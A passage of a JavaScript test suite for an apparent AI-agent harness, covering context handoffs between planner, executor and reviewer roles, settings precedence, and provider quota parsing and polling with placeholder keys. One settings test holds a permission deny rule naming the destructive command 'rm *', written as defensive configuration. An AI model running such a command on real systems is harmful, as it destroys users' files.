    {role:"assistant", provider:"fixture", model:"plan", stopReason:"toolUse", content:[
      {type:"text", text:"Delegate implementation."},
      {type:"toolCall", id:"h1", name:"harness_handoff", arguments:{to:"executor"}},
    ]},
    {role:"toolResult", toolCallId:"h1", toolName:"harness_handoff", isError:false, details:{from:"plan", to:"executor"}, content:[{type:"text", text:"Continue as executor."}]},
    {role:"assistant", provider:"fixture", model:"exec", stopReason:"toolUse", content:[
      {type:"text", text:"Edited src/a.ts and ran tests."},
      {type:"toolCall", id:"r1", name:"read", arguments:{path:"src/a.ts"}},
      {type:"toolCall", id:"b1", name:"bash", arguments:{command:"npm test"}},
    ]},
    {role:"toolResult", toolCallId:"r1", toolName:"read", isError:false, content:[{type:"text", text:huge}]},
    {role:"toolResult", toolCallId:"b1", toolName:"bash", isError:false, content:[{type:"text", text:"ok\n12 passed"}]},
    {role:"assistant", provider:"fixture", model:"exec", stopReason:"toolUse", content:[
      {type:"text", text:"Implementation complete; tests passed."},
      {type:"toolCall", id:"h2", name:"harness_handoff", arguments:{to:"review"}},
    ]},
    {role:"toolResult", toolCallId:"h2", toolName:"harness_handoff", isError:false, details:{from:"executor", to:"review"}, content:[{type:"text", text:"Continue as review."}]},
  ];
  const original = JSON.stringify(messages);
  const projected = projectRoleContext(messages, {
    role:"review", planKey:"fixture/plan", executorKey:"fixture/exec",
  });
  assert.equal(JSON.stringify(messages), original);
  const text = JSON.stringify(projected);
  assert.equal(projected[0].role, "system");
  assert.ok(text.includes("fix the bug"));
  assert.ok(text.includes("Role-scoped context"));
  assert.ok(text.includes("read: src/a.ts"));
  assert.ok(text.includes("bash: npm test → 12 passed"));
  assert.ok(text.includes("Implementation complete; tests passed."));
  assert.ok(!text.includes("HUGE_OUTPUT"));
  assert.ok(!text.includes("HUGE_TAIL"));
  const callIds = new Set();
  for (const message of projected) {
    if (message.role === "assistant" && Array.isArray(message.content)) {
      for (const block of message.content) if (block.type === "toolCall") callIds.add(block.id);
    }
  }
  for (const message of projected) {
    if (message.role === "toolResult") assert.ok(callIds.has(message.toolCallId));
  }
  // Planning/review own tool exchanges are preserved without proactive
  // clipping or budget shrinking; Pi's native compaction handles overflow.
  const recent = [
    {role:"system", content:"base"},
    {role:"user", content:"inspect"},
    {role:"assistant", stopReason:"toolUse", content:[
      {type:"text", text:"Reading."},
      {type:"toolCall", id:"q1", name:"read", arguments:{path:"big.txt"}},
    ]},
    {role:"toolResult", toolCallId:"q1", toolName:"read", isError:false, content:[{type:"text", text:"B".repeat(12000) + "TAIL_MARKER"}]},
  ];
  const preservedPlan = projectRoleContext(recent, {role:"plan", planKey:"fixture/plan", executorKey:"fixture/exec"});
  assert.equal(preservedPlan.length, recent.length);
  assert.equal(preservedPlan[3].content[0].text, "B".repeat(12000) + "TAIL_MARKER");
  assert.ok(estimateMessagesTokens(preservedPlan) > 3000);
  // Compaction summaries are preserved verbatim in the role projection.
  const summary = "SUMMARY_START_" + "s".repeat(100000) + "SUMMARY_END";
  const compacted = projectRoleContext([
    {role:"system", content:"base"},
    {role:"compactionSummary", summary, tokensBefore:123},
    {role:"user", content:"next"},
  ], {role:"plan", planKey:"fixture/plan", executorKey:"fixture/exec"});
  assert.equal(compacted[1].summary, summary);
  assert.ok(JSON.stringify(compacted).includes("SUMMARY_END"));
  // A realistic 272K planning window keeps long user requirements verbatim,
  // including constraints in the middle of the text, across executor phases.
  const requirement = "REQ_START_" + "a".repeat(40000) + "REQ_MIDDLE" + "b".repeat(40000) + "REQ_END";
  const longProjection = projectRoleContext([
    {role:"system", content:"base"},
    {role:"user", content:requirement},
    {role:"assistant", provider:"fixture", model:"plan", stopReason:"toolUse", content:[
      {type:"toolCall", id:"h1", name:"harness_handoff", arguments:{to:"executor"}},
    ]},
    {role:"toolResult", toolCallId:"h1", toolName:"harness_handoff", isError:false, details:{from:"plan", to:"executor"}, content:[{type:"text", text:"Continue as executor."}]},
    {role:"assistant", provider:"fixture", model:"exec", stopReason:"toolUse", content:[
      {type:"toolCall", id:"r1", name:"read", arguments:{path:"src/a.ts"}},
    ]},
    {role:"toolResult", toolCallId:"r1", toolName:"read", isError:false, content:[{type:"text", text:"EXEC_RAW_".repeat(10000)}]},
    {role:"assistant", provider:"fixture", model:"exec", stopReason:"toolUse", content:[
      {type:"text", text:"Implementation complete."},
      {type:"toolCall", id:"h2", name:"harness_handoff", arguments:{to:"review"}},
    ]},
    {role:"toolResult", toolCallId:"h2", toolName:"harness_handoff", isError:false, details:{from:"executor", to:"review"}, content:[{type:"text", text:"Continue as review."}]},
  ], {role:"review", planKey:"fixture/plan", executorKey:"fixture/exec"});
  const longText = JSON.stringify(longProjection);
  assert.equal(longProjection[1].content, requirement);
  assert.ok(longText.includes("REQ_MIDDLE"));
  assert.ok(longText.includes("REQ_END"));
  assert.ok(longText.includes("read: src/a.ts"));
  assert.ok(!longText.includes("EXEC_RAW"));
  // Earlier manual turns on the same physical executor model stay ordinary
  // assistant history unless an explicit handoff put the branch in execution.
  const manualProjection = projectRoleContext([
    {role:"system", content:"base"},
    {role:"user", content:"manual question"},
    {role:"assistant", provider:"fixture", model:"exec", stopReason:"stop", content:[{type:"text", text:"MANUAL_HISTORY_ANSWER"}]},
    {role:"user", content:"follow up"},
  ], {role:"review", planKey:"fixture/plan", executorKey:"fixture/exec"});
  assert.ok(manualProjection.some(message => message.role === "assistant" && JSON.stringify(message.content).includes("MANUAL_HISTORY_ANSWER")));
  assert.ok(!JSON.stringify(manualProjection).includes("Role-scoped context"));
  // Executor checkpoint notes and ledger targets are not capped by old fixed
  // character budgets; full raw output remains searchable on the branch.
  const longExecutorNote = "EXEC_NOTE_START_" + "n".repeat(4000) + "EXEC_NOTE_END";
  const longPath = "src/" + "p".repeat(600) + ".ts";
  const ledgerProjection = projectRoleContext([
    {role:"user", content:"implement"},
    {role:"assistant", provider:"fixture", model:"plan", stopReason:"toolUse", content:[
      {type:"toolCall", id:"h1", name:"harness_handoff", arguments:{to:"executor"}},
    ]},
    {role:"toolResult", toolCallId:"h1", toolName:"harness_handoff", isError:false, details:{from:"plan", to:"executor"}, content:[{type:"text", text:"Continue as executor."}]},
    {role:"assistant", provider:"fixture", model:"exec", stopReason:"toolUse", content:[
      {type:"text", text:longExecutorNote},
      {type:"toolCall", id:"r1", name:"read", arguments:{path:longPath}},
    ]},
    {role:"toolResult", toolCallId:"r1", toolName:"read", isError:false, content:[{type:"text", text:"RAW_EXEC_OUTPUT_OMITTED"}]},
    {role:"assistant", provider:"fixture", model:"exec", stopReason:"toolUse", content:[
      {type:"toolCall", id:"h2", name:"harness_handoff", arguments:{to:"review"}},
    ]},
    {role:"toolResult", toolCallId:"h2", toolName:"harness_handoff", isError:false, details:{from:"executor", to:"review"}, content:[{type:"text", text:"Continue as review."}]},
  ], {role:"review", planKey:"fixture/plan", executorKey:"fixture/exec"});
  const ledgerText = JSON.stringify(ledgerProjection);
  assert.ok(ledgerText.includes("EXEC_NOTE_END"));
  assert.ok(ledgerText.includes(longPath));
  assert.ok(!ledgerText.includes("RAW_EXEC_OUTPUT_OMITTED"));
});

test("project settings cannot grant capabilities and reset to global model and effort", t => {
  const {cwd,dir}=harness(t);
  patchHarness({models:{mode:"roles",roles:{executor:"test/global"},efforts:{executor:"high"}}, customize:{enabled:true,prompt:"global"}});
  patchProject(cwd,{models:{roles:{executor:null},efforts:{executor:null}},customize:{prompt:null}});
  assert.equal(harnessLayers(cwd).effective.models.roles.executor,"test/global");
  patchProject(cwd,{workspace:{terminal:true},permissions:{enabled:false,preset:"permissive",allow:["write:out"],deny:["bash:rm *"]},models:{mode:"adaptive",side:true,roles:{executor:"test/local"},efforts:{executor:"low"}},customize:{enabled:false,prompt:"project"}});
  const {effective}=harnessLayers(cwd);
  assert.equal(effective.models.mode,"roles"); assert.equal(effective.models.side,false);
  assert.equal(effective.models.efforts.executor,"low"); assert.equal(effective.models.roles.executor,"test/local");
  assert.equal(effective.workspace.terminal,false);
  assert.equal(effective.permissions.enabled,true); assert.equal(effective.permissions.preset,"permissive");
  assert.deepEqual(effective.permissions.allow,["write:out"]); assert.deepEqual(effective.permissions.deny,["bash:rm *"]);
  assert.equal(effective.customize.prompt,"project"); assert.ok(effective.customize.enabled);
  assert.equal(harnessLayers(dir).effective.customize.prompt,"global");
  patchProject(cwd,{models:{roles:{executor:null},efforts:{executor:null}}});
  assert.equal(harnessLayers(cwd).effective.models.efforts.executor,"high");
  assert.equal(harnessLayers(cwd).effective.models.roles.executor,"test/global");
  patchHarness({models:{adaptive:{allowedResources:["a/1","a/2"],maxConcurrency:4}}});
  patchProject(cwd,{models:{adaptive:{allowedResources:["a/2","b/1"],maxConcurrency:16}}});
  const narrowed = harnessLayers(cwd).effective.models.adaptive;
  assert.deepEqual(narrowed.allowedResources, ["a/2"]);
  assert.equal(narrowed.maxConcurrency, 4);
});

test("native quota distinguishes subscription windows from RPM and missing data", () => {
  const rows=budgetWindows("test",{info:{budget_limits:[{budget_duration:"3h",max_budget:20},{budget_duration:"12h",max_budget:100},{budget_duration:"24h",max_budget:120}],budget_limits_usage:{"3h":{current_spend:5},"12h":{current_spend:80}}}});
  assert.deepEqual(rows.map(r=>[r.window,r.remaining]),[["3h",.75],["12h",.2]]);
  assert.deepEqual(responseWindows("test",{"x-ratelimit-remaining-requests":"80"}),[]);
  const headers = {"x-codex-primary-used-percent":"25","x-codex-primary-window-minutes":"300","x-codex-primary-reset-at":"1700000000","anthropic-ratelimit-unified-7d-utilization":"0.5","anthropic-ratelimit-unified-7d-reset":"1700000100"};
  assert.deepEqual(responseWindows("test",headers).map(r=>[r.window,r.remaining,r.resetAt]),[["5h",.75,1700000000000],["7d",.5,1700000100000]]);
});

test("provider quota events are validated and kept separate from response headers", async t => {
  const {pi, ctx, events} = harness(t);
  ctx.model = { provider:"fixture", id:"main", api:"openai", contextWindow:8192 };
  const published = [];
  t.mock.timers.enable({apis:["Date"]});
  installQuota(pi, (_ctx, rows, mode, provider) => published.push([rows, mode, provider]));
  await events.session_start({}, ctx);
  const payload = { provider:"fixture", timestamp:1234, windows:[{window:"5h", remaining:0.75, source:"Key", resetAt:1700000200}, {window:"7d", remaining:1.2, source:"Bad"}, {window:"", remaining:0.5}] };
  const parsed = parseProviderQuotaEvent(payload);
  assert.deepEqual(parsed.rows.map(r=>[r.window,r.remaining,r.source,r.timestamp,r.resetAt]), [["5h",0.75,"Key",1234,1700000200000]]);
  assert.equal(parseProviderQuotaEvent({provider:"", windows:[]}), undefined);
  pi.events.emit(PROVIDER_QUOTA_EVENT, payload);
  assert.deepEqual(published.at(-1)[0].map(r=>[r.provider,r.window,r.remaining,r.source]), [["fixture","5h",0.75,"Key"]]);
  assert.equal(published.at(-1)[1], "provider");
  pi.events.emit(PROVIDER_QUOTA_EVENT, {provider:"other", windows:[{window:"5h", remaining:0.2}]});
  assert.deepEqual([published.at(-1)[0][0].provider, published.at(-1)[1], published.at(-1)[2]], ["other", "provider", "other"]);
  events.model_select({}, {...ctx, model:{provider:"other", id:"x", api:"openai"}});
  assert.equal(published.at(-1)[0][0].provider, "other");
  assert.deepEqual(responseWindows("test",{"x-ratelimit-remaining-requests":"80"}),[]);
  const headers = {"x-codex-primary-used-percent":"25","x-codex-primary-window-minutes":"300","x-codex-primary-reset-at":"1700000000","anthropic-ratelimit-unified-7d-utilization":"0.5","anthropic-ratelimit-unified-7d-reset":"1700000100"};
  assert.deepEqual(responseWindows("test",headers).map(r=>[r.window,r.remaining,r.resetAt]),[["5h",.75,1700000000000],["7d",.5,1700000100000]]);
});

test("quota merges independent windows, clears one source and stops waiting for hung auth", async t => {
  const tracker = new TelemetryTracker();
  const row = (window, source = "HTTP") => ({provider:"test",window,remaining:.5,source,timestamp:1});
  tracker.mergeQuotas([row("5h")]);
  tracker.mergeQuotas([row("7d")]);
  assert.deepEqual(tracker.quotas.map(q=>q.window),["5h","7d"]);
  tracker.mergeQuotas([row("24h","Key")],"remote");
  assert.deepEqual(tracker.quotas.map(q=>q.source),["HTTP","HTTP","Key"]);
  tracker.mergeQuotas([row("5h")],"http");
  assert.deepEqual(tracker.quotas.map(q=>q.source),["Key","HTTP"]);
  tracker.mergeQuotas([],"provider");
  assert.deepEqual(tracker.quotas,[]);
  tracker.quotas=[{...row("5h"),provider:"other"}];
  tracker.mergeQuotas([],"provider");
  assert.equal(tracker.quotas.length,0);
  const {pi,ctx,events}=harness(t);
  t.mock.timers.enable({apis:["Date"]});
  installQuota(pi,(_ctx,rows,mode,provider)=>tracker.mergeQuotas(rows,mode,provider));
  ctx.model={provider:"test",id:"fixture",api:"openai"};
  await events.session_start({},ctx);
  assert.deepEqual(tracker.quotas,[]);
  pi.events.emit(PROVIDER_QUOTA_EVENT,{provider:"test",timestamp:1,windows:[{window:"5h",remaining:0.4,source:"Key"}]});
  assert.deepEqual(tracker.quotas.map(q=>[q.provider,q.window,q.remaining]),[["test","5h",0.4]]);
  tracker.mergeQuotas([{...row("5h", "API"), provider:"other"}], "api", "other");
  tracker.mergeQuotas([], "provider", "test");
  assert.deepEqual(tracker.quotas.map(q => [q.provider, q.source]), [["other", "API"]]);
  tracker.mergeQuotas([], "api", "other");
  assert.deepEqual(tracker.quotas, []);
  pi.events.emit(PROVIDER_QUOTA_EVENT,{provider:"test",timestamp:2,windows:[]});
  assert.deepEqual(tracker.quotas,[]);
  tracker.mergeQuotas([{...row("5h", "HTTP"), origin:"http"}]);
  tracker.mergeQuotas([{...row("5h", "Key"), origin:"event"}], "provider", "test", "event");
  assert.deepEqual(tracker.quotas.map(q => [q.source, q.origin]), [["HTTP", "http"], ["Key", "event"]]);
  tracker.mergeQuotas([], "provider", "test", "event");
  assert.deepEqual(tracker.quotas.map(q => [q.source, q.origin]), [["HTTP", "http"]]);
  tracker.mergeQuotas([{...row("5h", "API"), origin:"api:a"}], "api", "test", "api:a");
  tracker.mergeQuotas([{...row("7d", "API"), origin:"api:b"}], "api", "test", "api:b");
  tracker.mergeQuotas([], "api", "test", "api:a");
  assert.deepEqual(tracker.quotas.map(q => [q.window, q.origin]).sort(), [["5h", "http"], ["7d", "api:b"]]);
});

test("custom quota APIs validate config, parse mapped payloads and poll with env auth only", async t => {
  const api = { provider: "custom", url: "https://quota.example.test/usage", env: "TEST_QUOTA_KEY", window: "month", remainingPath: "data.remaining", totalPath: "data.total", unit: "amount", resetAtPath: "data.reset" };
  assert.equal(validateQuotaApis([api]).length, 1);
  for (const bad of [
    { ...api, url: "http://quota.example.test/usage" },
    { ...api, url: "https://user:pass@quota.example.test/usage" },
    { ...api, env: "BAD-ENV" },
    { ...api, authHeader: "Cookie" },
    { ...api, remainingPath: "data.__proto__.x" },
    { ...api, unknown: true },
  ]) assert.throws(() => validateQuotaApis([bad]));
  assert.deepEqual(parseQuotaPayload("custom", api, { data: { remaining: 25, total: 100, reset: 1700000000 } }, 99).map(r => [r.window, r.remaining, r.source, r.timestamp, r.resetAt]), [["month", .25, "API", 99, 1700000000000]]);
  assert.deepEqual(parseQuotaPayload("custom", { provider: "custom", url: "https://quota.example.test/usage", windowsPath: "windows" }, { windows: [{ window: "5h", remaining: .4, resetAt: "2026-01-02T03:04:05Z" }, { window: "bad", remaining: 2 }] }, 99).map(r => [r.window, r.remaining, r.resetAt]), [["5h", .4, Date.parse("2026-01-02T03:04:05Z")]]);
  assert.deepEqual(parseQuotaPayload("custom", { ...api, format: "openrouter-credits", window: "Credits" }, { data: { total_credits: 10, total_usage: 7.5 } }, 99).map(r => [r.window, r.remaining]), [["Credits", .25]]);
  assert.deepEqual(parseQuotaPayload("custom", { provider: "custom", url: "https://quota.example.test/usage", format: "budget" }, { info: { budget_limits: [{ budget_duration: "1d", max_budget: 20 }], budget_limits_usage: { "1d": { current_spend: 5 } } } }, 99).map(r => [r.window, r.remaining, r.source]), [["24h", .75, "API"]]);

  const { pi, ctx, events } = harness(t);
  const oldKey = process.env.TEST_QUOTA_KEY, oldOffline = process.env.PI_OFFLINE;
  process.env.TEST_QUOTA_KEY = "test-secret-value";
  delete process.env.PI_OFFLINE;
  t.after(() => { if (oldKey === undefined) delete process.env.TEST_QUOTA_KEY; else process.env.TEST_QUOTA_KEY = oldKey; if (oldOffline === undefined) delete process.env.PI_OFFLINE; else process.env.PI_OFFLINE = oldOffline; });
  ctx.model = { provider: "custom", id: "main", api: "openai" };
  const calls = [];
  const fetchImpl = async (url, init) => {
    calls.push([url, init]);
    return { ok: true, headers: { get: () => null }, body: null, text: async () => JSON.stringify({ windows: [{ window: "5h", remaining: .6 }] }) };
  };
  const published = [], origins = [];
  const standardApi = { provider: "custom", url: api.url, env: api.env };
  installQuota(pi, (_ctx, rows, mode, provider, origin) => { published.push([rows, mode, provider]); origins.push(origin); }, { config: { quotaApis: [standardApi] }, fetch: fetchImpl });
  await events.session_start({}, ctx);
  await new Promise(resolve => setImmediate(resolve));
  await new Promise(resolve => setImmediate(resolve));
  assert.equal(calls.length, 1);
  assert.equal(calls[0][0], api.url);
  assert.equal(calls[0][1].headers.Authorization, "Bearer test-secret-value");
  assert.equal(calls[0][1].redirect, "error");
  assert.deepEqual(published.at(-1).map((v, i) => i === 0 ? v.map(r => [r.provider, r.window, r.remaining, r.source]) : v), [[["custom", "5h", .6, "API"]], "api", "custom"]);
  assert.equal(origins.at(-1), "api:0");
  events.session_shutdown({});

  let disabledCalls = 0;
  installQuota(pi, () => {}, { config: { quotaProviders: { custom: false }, quotaApis: [api] }, fetch: async () => { disabledCalls++; throw new Error("unexpected"); } });
  await events.session_start({}, ctx);
  await new Promise(resolve => setImmediate(resolve));
  assert.equal(disabledCalls, 0);
  events.session_shutdown({});

  process.env.PI_OFFLINE = "1";
  let offlineCalls = 0;
  installQuota(pi, () => {}, { config: { quotaApis: [standardApi] }, fetch: async () => { offlineCalls++; throw new Error("unexpected"); } });
  await events.session_start({}, ctx);
  await new Promise(resolve => setImmediate(resolve));
  assert.equal(offlineCalls, 0);
  events.session_shutdown({});
});

test("built-in OpenRouter quota query uses env auth and the account source", async t => {
  const { pi, ctx, events } = harness(t);
  const oldKey = process.env.OPENROUTER_API_KEY, oldOffline = process.env.PI_OFFLINE;
  process.env.OPENROUTER_API_KEY = "openrouter-test-secret";
  delete process.env.PI_OFFLINE;
  t.after(() => { if (oldKey === undefined) delete process.env.OPENROUTER_API_KEY; else process.env.OPENROUTER_API_KEY = oldKey; if (oldOffline === undefined) delete process.env.PI_OFFLINE; else process.env.PI_OFFLINE = oldOffline; });
  ctx.model = { provider: "openrouter", id: "main", api: "openai" };
  const calls = [], published = [];
  installQuota(pi, (_ctx, rows, mode, provider) => published.push([rows, mode, provider]), {
    fetch: async (url, init) => {
      calls.push([url, init]);
      return { ok: true, headers: { get: () => null }, body: null, text: async () => JSON.stringify({ data: { total_credits: 10, total_usage: 2.5 } }) };
    },
  });
  await events.session_start({}, ctx);
  await new Promise(resolve => setImmediate(resolve));
  await new Promise(resolve => setImmediate(resolve));
  assert.equal(calls.length, 1);
  assert.equal(calls[0][0], "https://openrouter.ai/api/v1/credits");
  assert.equal(calls[0][1].headers.Authorization, "Bearer openrouter-test-secret");
  assert.equal(calls[0][1].redirect, "error");
  assert.deepEqual(published.at(-1)[0].map(r => [r.provider, r.window, r.remaining, r.source]), [["openrouter", "Credits", .75, "Account"]]);
  assert.equal(published.at(-1)[1], "remote");
  events.session_shutdown({});
});

test("Codex stream rate limits and routed response headers attach to the physical provider", async t => {
  const stream = codexStreamWindows("openai-codex", {
    type: "codex.rate_limits",
    rate_limits: {
      primary: { used_percent: 25, window_minutes: 300, reset_at: 1700000000 },
      secondary: { used_percent: 80, window_minutes: 10080, resets_at: 1700000100 },
      credits: { balance: 12 },
    },
  }, 99);
  assert.deepEqual(stream.map(r => [r.provider, r.window, r.remaining, r.source, r.timestamp, r.resetAt]), [
    ["openai-codex", "5h", .75, "Stream", 99, 1700000000000],
    ["openai-codex", "7d", .2, "Stream", 99, 1700000100000],
  ]);
  assert.deepEqual(codexStreamWindows("openai-codex", { type: "response.output_text.delta", delta: "ok" }), []);

  const { pi, ctx, events } = harness(t);
  ctx.model = { provider: "pi-harness", id: "orchestrator", api: "pi-virtual" };
  const published = [];
  installQuota(pi, (_ctx, rows, mode, provider, origin) => published.push([rows, mode, provider, origin]), {
    resolveProvider: () => "openai-codex",
  });
  await events.session_start({}, ctx);
  events.after_provider_response({
    status: 200,
    headers: {
      "x-codex-primary-used-percent": "25",
      "x-codex-primary-window-minutes": "300",
      "x-codex-primary-reset-at": "1700000000",
    },
  }, ctx);
  assert.deepEqual(published.at(-1)[0].map(r => [r.provider, r.window, r.remaining, r.source]), [["openai-codex", "5h", .75, "HTTP"]]);
  events.provider_stream_event({
    type: "provider_stream_event",
    provider: "openai-codex",
    api: "openai-codex-responses",
    model: "gpt-test",
    data: { type: "codex.rate_limits", rate_limits: { primary: { used_percent: 40, window_minutes: 300, reset_at: 1700000200 } } },
  }, ctx);
  assert.deepEqual(published.at(-1)[0].map(r => [r.provider, r.window, r.remaining, r.source]), [["openai-codex", "5h", .6, "Stream"]]);
  events.provider_stream_event({
    type: "provider_stream_event",
    provider: "pi-harness",
    api: "pi-virtual",
    model: "orchestrator",
    data: { rate_limits: { primary: { used_percent: 1, window_minutes: 60 } } },
  }, ctx);
  assert.equal(published.length, 2);
  events.session_shutdown({});
});

test("quota refresh re-queries configured providers without a chat request", async t => {
  const { pi, ctx, events } = harness(t);
  const oldKey = process.env.TEST_QUOTA_KEY;
  process.env.TEST_QUOTA_KEY = "test-secret-value";
  t.after(() => { if (oldKey === undefined) delete process.env.TEST_QUOTA_KEY; else process.env.TEST_QUOTA_KEY = oldKey; });
  ctx.model = { provider: "fixture", id: "main", api: "openai" };
  let calls = 0;
  const published = [];
  const refresh = installQuota(pi, (_ctx, rows, mode, provider) => published.push([rows, mode, provider]), {
    config: { quotaApis: [{ provider: "custom", url: "https://quota.example.test/usage", env: "TEST_QUOTA_KEY" }] },
    fetch: async () => {
      calls++;
      return { ok: true, headers: { get: () => null }, body: null, text: async () => JSON.stringify({ windows: [{ window: "5h", remaining: 0.2 + calls * 0.1 }] }) };
    },
  });
  await events.session_start({}, ctx);
  await new Promise(resolve => setImmediate(resolve));
  await new Promise(resolve => setImmediate(resolve));
  assert.equal(calls, 1);
  const startedAt = Date.now();
  t.mock.timers.enable({apis:["Date"], now: startedAt + 6_000});
  await refresh(ctx, 5_000);
  assert.equal(calls, 2);
  assert.equal(published.at(-1)[0][0].remaining, 0.4);
  events.session_shutdown({});
});

test("provider quota events published before session start are replayed once context exists", async t => {
  const { pi, ctx, events } = harness(t);
  const published = [];
  installQuota(pi, (_ctx, rows, mode, provider, origin) => published.push([rows, mode, provider, origin]));
  pi.events.emit(PROVIDER_QUOTA_EVENT, { provider: "early", timestamp: 5, windows: [{ window: "5h", remaining: .8 }] });
  assert.equal(published.length, 0);
  ctx.model = { provider: "fixture", id: "main", api: "openai" };
  await events.session_start({}, ctx);
  assert.deepEqual(published.at(-1).map((v, i) => i === 0 ? v.map(r => [r.provider, r.window, r.remaining, r.origin]) : v), [[["early", "5h", .8, "event"]], "provider", "early", "event"]);
  events.session_shutdown({});
});

test("built-in provider quota parsers normalize windows and reset timestamps", () => {
  const now = Date.UTC(2026, 11, 30, 6, 0, 0);

  const codex = parseCodexUsagePayload("openai-codex", {
    rate_limit: {
      primary_window: { used_percent: 23, limit_window_seconds: 18000, reset_at: 1798615200 },
      secondary_window: { used_percent: 59, limit_window_seconds: 604800, reset_after_seconds: 7200 },
    },
  }, now);
  assert.deepEqual(codex.map(r => [r.provider, r.window, r.remaining, r.resetAt, r.source]), [
    ["openai-codex", "5h", 0.77, 1798615200000, "Account"],
    ["openai-codex", "7d", 0.41, now + 7200 * 1000, "Account"],
  ]);

  const anthropic = parseAnthropicUsagePayload("anthropic", {
    five_hour: { utilization: 37.5, resets_at: "2026-12-30T08:00:00Z" },
    seven_day: { utilization: 20, resets_at: "2027-01-05T00:00:00Z" },
    seven_day_opus: null,
    seven_day_sonnet: { utilization: 5, resets_at: "2027-01-05T00:00:00Z" },
    extra_usage: { is_enabled: true, monthly_limit: 100, used_credits: 25 },
  }, now);
  assert.deepEqual(anthropic.map(r => [r.window, r.remaining, r.resetAt]), [
    ["5h", 0.625, Date.parse("2026-12-30T08:00:00Z")],
    ["7d", 0.8, Date.parse("2027-01-05T00:00:00Z")],
    ["7d Sonnet", 0.95, Date.parse("2027-01-05T00:00:00Z")],
    ["Extra", 0.75, undefined],
  ]);

  const orKey = parseOpenRouterKeyPayload("openrouter", {
    data: { limit: 100, limit_remaining: 75, limit_reset: "daily" },
  }, now);
  assert.deepEqual(orKey.map(r => [r.window, r.remaining, r.resetAt]), [
    ["24h", 0.75, Date.UTC(2026, 11, 31, 0, 0, 0)],
  ]);

  const kimi = parseKimiUsagePayload("kimi-coding", {
    usage: { limit: "100", used: "33", remaining: "67", resetTime: "2027-01-03T00:00:00Z" },
    limits: [
      {
        window: { duration: 300, timeUnit: "TIME_UNIT_MINUTE" },
        detail: { limit: "100", used: "10", remaining: "90", resetTime: "2026-12-30T09:00:00Z" },
      },
    ],
  }, now);
  assert.deepEqual(kimi.map(r => [r.window, r.remaining, r.resetAt]), [
    ["5h", 0.9, Date.parse("2026-12-30T09:00:00Z")],
    ["Quota", 0.67, Date.parse("2027-01-03T00:00:00Z")],
  ]);

  const zai = parseZaiUsagePayload("zai", {
    data: {
      limits: [
        { type: "TOKENS_LIMIT", unit: 3, number: 5, percentage: 16, nextResetTime: 1798620000000 },
        { type: "CREDIT_LIMIT", unit: 6, number: 1, percentage: 40, nextResetTime: 1799000000000 },
        { type: "TIME_LIMIT", unit: 5, number: 1, percentage: 0, nextResetTime: 1799500000000 },
      ],
    },
  }, now);
  assert.deepEqual(zai.map(r => [r.window, r.remaining, r.resetAt]), [
    ["5h", 0.84, 1798620000000],
    ["7d", 0.6, 1799000000000],
  ]);

  assert.deepEqual(parseMinimaxUsagePayload("minimax", {
    base_resp: { status_code: 1004, status_msg: "cookie is missing" },
    model_remains: [{ model_name: "general", current_interval_used_percent: "10%" }],
  }, now), []);

  const minimax = parseMinimaxUsagePayload("minimax-cn", {
    base_resp: { status_code: 0 },
    model_remains: [
      { model_name: "video", current_interval_status: 3 },
      {
        model_name: "general",
        current_interval_status: 1,
        current_interval_total_count: 100,
        // MiniMax reports remaining count in current_interval_usage_count
        current_interval_usage_count: 72,
        remains_time: 5400000,
        current_weekly_status: 1,
        current_weekly_used_percent: "35%",
        weekly_end_time: 1799000000000,
      },
    ],
  }, now);
  assert.deepEqual(minimax.map(r => [r.window, r.remaining, r.resetAt]), [
    ["5h", 0.72, now + 5400000],
    ["7d", 0.65, 1799000000000],
  ]);

  const copilot = parseCopilotUsagePayload("github-copilot", {
    quota_reset_date: "2027-01-01T00:00:00Z",
    quota_snapshots: {
      chat: { unlimited: true, percent_remaining: 0 },
      premium_interactions: { entitlement: 1000, remaining: 755, percent_remaining: 75.5, unlimited: false },
    },
  }, now);
  assert.deepEqual(copilot.map(r => [r.window, r.remaining, r.resetAt]), [
    ["Premium", 0.755, Date.parse("2027-01-01T00:00:00Z")],
  ]);
});

test("QuotaPoller auto-discovers built-in providers, honors OAuth/header rules, backs off on 429 and prunes disabled", async t => {
  const { ctx } = harness(t);
  const oldOffline = process.env.PI_OFFLINE;
  delete process.env.PI_OFFLINE;
  t.after(() => { if (oldOffline === undefined) delete process.env.PI_OFFLINE; else process.env.PI_OFFLINE = oldOffline; });

  // Active model is unrelated; discovery must come from modelRegistry.
  ctx.model = { provider: "unrelated", id: "m", api: "openai" };
  const fakePayload = Buffer.from(JSON.stringify({ "https://api.openai.com/auth": { chatgpt_account_id: "acct_123" } })).toString("base64url");
  const codexJwt = `hdr.${fakePayload}.sig`;

  ctx.modelRegistry = {
    getAvailable: () => [
      { provider: "openai-codex", id: "gpt-5" },
      { provider: "anthropic", id: "claude-sonnet" },
      { provider: "kimi-coding", id: "k2" },
    ],
    getProviderAuthStatus: (id) => ({ configured: ["openai-codex", "anthropic", "kimi-coding"].includes(id) }),
    getProviderAuth: async (provider) => {
      if (provider === "openai-codex") return { source: "OAuth", auth: { apiKey: codexJwt } };
      if (provider === "anthropic") return { source: "API key", auth: { apiKey: "sk-ant-api-not-oauth" } };
      if (provider === "kimi-coding") return { source: "OAuth", auth: { headers: { Authorization: "Bearer kimi-access-token" } } };
      return undefined;
    },
    isUsingOAuth: () => false,
  };

  const calls = [];
  let kimiStatus = 200;
  let kimiCalls = 0;
  const poller = createQuotaPoller({
    fetch: async (url, init) => {
      calls.push([url, init.headers]);
      if (url.includes("chatgpt.com/backend-api/wham/usage")) {
        return {
          ok: true,
          headers: { get: () => null },
          body: null,
          text: async () => JSON.stringify({ rate_limit: { primary_window: { used_percent: 20, limit_window_seconds: 18000, reset_after_seconds: 3600 } } }),
        };
      }
      if (url.includes("api.kimi.com/coding/v1/usages")) {
        kimiCalls += 1;
        if (kimiStatus === 429) {
          return { ok: false, status: 429, headers: { get: (k) => k.toLowerCase() === "retry-after" ? "120" : null }, body: null, text: async () => "" };
        }
        return {
          ok: true,
          headers: { get: () => null },
          body: null,
          text: async () => JSON.stringify({ limits: [{ window: { duration: 300, timeUnit: "TIME_UNIT_MINUTE" }, detail: { limit: "100", remaining: "60", resetTime: "2026-12-30T10:00:00Z" } }] }),
        };
      }
      throw new Error(`unexpected url: ${url}`);
    },
  });

  await poller.refresh(ctx, { config: {}, force: true });
  // Anthropic standard API key must be skipped; Codex & Kimi must be queried.
  assert.equal(calls.some(([u]) => u.includes("anthropic.com")), false);
  const codexCall = calls.find(([u]) => u.includes("chatgpt.com"));
  assert.ok(codexCall);
